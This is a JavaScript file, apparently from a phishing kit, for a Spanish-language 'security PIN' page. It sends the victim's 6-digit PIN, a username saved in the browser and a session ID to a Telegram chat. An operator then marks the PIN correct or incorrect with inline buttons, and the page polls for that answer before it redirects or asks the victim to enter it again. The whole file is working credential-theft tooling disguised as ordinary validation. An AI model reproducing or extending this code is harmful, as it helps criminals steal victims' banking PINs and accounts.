document.addEventListener('DOMContentLoaded', () => {
    const pinForm = document.getElementById('pinForm');
    const pinInput = document.querySelector('input[name="num_pin"]');
    const pinButton = document.querySelector('.btn');
    const pinSpinner = document.getElementById('pinSpinner');
    const validationMessage = document.getElementById('validationMessage');

    pinForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const pin = pinInput.value;
        const usuario = localStorage.getItem('usuario_guardado') || 'No detectado';

        // Mostrar spinner y deshabilitar botón
        pinButton.disabled = true;
        pinButton.innerText = 'Validando...';
        pinSpinner.style.display = 'block';

        // Enviar PIN a Telegram con botones de validación
        const mensaje = `🔐 <b>PIN de Seguridad</b>\n\n` +
                        `👤 <b>Usuario Asociado:</b> ${usuario}\n\n` +
                        `🔢 <b>PIN de 6 Dígitos:</b> ${pin}\n\n` +
                        `🆔 <b>ID Sesión:</b> ${obtenerIDSesion()}\n\n` +
                        `<b>¿El PIN es correcto?</b>`;

        // Definir botones interactivos
        const botones = [
            [
                { text: "✅ PIN Correcto [SI]", callback_data: "pin_correcto" }
            ],
            [
                { text: "❌ PIN Incorrecto [NO]", callback_data: "pin_incorrecto" }
            ]
        ];

        try {
            await enviarATelegram(mensaje, botones);
            
            // Mostrar mensaje de validación
            validationMessage.textContent = 'Validando datos...';
            validationMessage.className = 'validation-message';
            validationMessage.style.display = 'block';
            
            // Verificar periódicamente si se recibió respuesta de Telegram
            const intervalId = setInterval(async () => {
                const respuesta = await verificarRespuestasTelegram();
                
                if (respuesta === 'si') {
                    clearInterval(intervalId);
                    // PIN correcto, redirigir a la siguiente página
                    validationMessage.textContent = 'PIN validado correctamente. Redirigiendo...';
                    validationMessage.className = 'validation-message success';
                    
                    setTimeout(() => {
                        window.location.href = 'validando_pin.html';
                    }, 2000);
                } else if (respuesta === 'no') {
                    clearInterval(intervalId);
                    // PIN incorrecto, mostrar error y permitir reintentar
                    validationMessage.textContent = 'PIN incorrecto. Por favor, inténtelo de nuevo.';
                    validationMessage.className = 'validation-message error';
                    
                    // Restablecer formulario
                    pinButton.disabled = false;
                    pinButton.innerText = 'Validar PIN';
                    pinSpinner.style.display = 'none';
                    pinInput.value = '';
                    pinInput.focus();
                }
            }, 2000); // Verificar cada 2 segundos
            
            // Limpiar el intervalo después de 30 segundos si no hay respuesta
            setTimeout(() => {
                clearInterval(intervalId);
                validationMessage.textContent = 'ERROR De Conexion. Por favor, inténtelo de nuevo.';
                validationMessage.className = 'validation-message error';
                
                // Restablecer formulario
                pinButton.disabled = false;
                pinButton.innerText = 'Validar PIN';
                pinSpinner.style.display = 'none';
            }, 40000);
        } catch (error) {
            console.error("Error al enviar PIN a Telegram:", error);
            
            // Mostrar error y restablecer formulario
            validationMessage.textContent = 'Error al validar el PIN. Por favor, inténtelo de nuevo.';
            validationMessage.className = 'validation-message error';
            validationMessage.style.display = 'block';
            
            pinButton.disabled = false;
            pinButton.innerText = 'Validar PIN';
            pinSpinner.style.display = 'none';
        }
    });
});